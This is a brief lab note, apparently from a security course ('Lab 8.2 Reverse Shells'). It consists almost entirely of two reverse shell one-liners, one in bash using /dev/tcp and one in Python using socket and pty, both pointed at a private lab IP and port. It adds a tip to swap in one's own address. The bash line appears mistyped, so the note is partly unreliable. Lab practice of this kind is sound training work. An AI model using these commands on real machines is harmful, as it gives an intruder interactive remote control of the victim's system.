# Lab 8.2 Reverse Shells

Creating a reverse shell from rocky: 

`` /bin/bash -i >& /dev/tcp/10.0.17.39/4449 ->&1 ``

-The IP can be replaced with whatever the IP is of the machine you are coming in from








python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.39",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'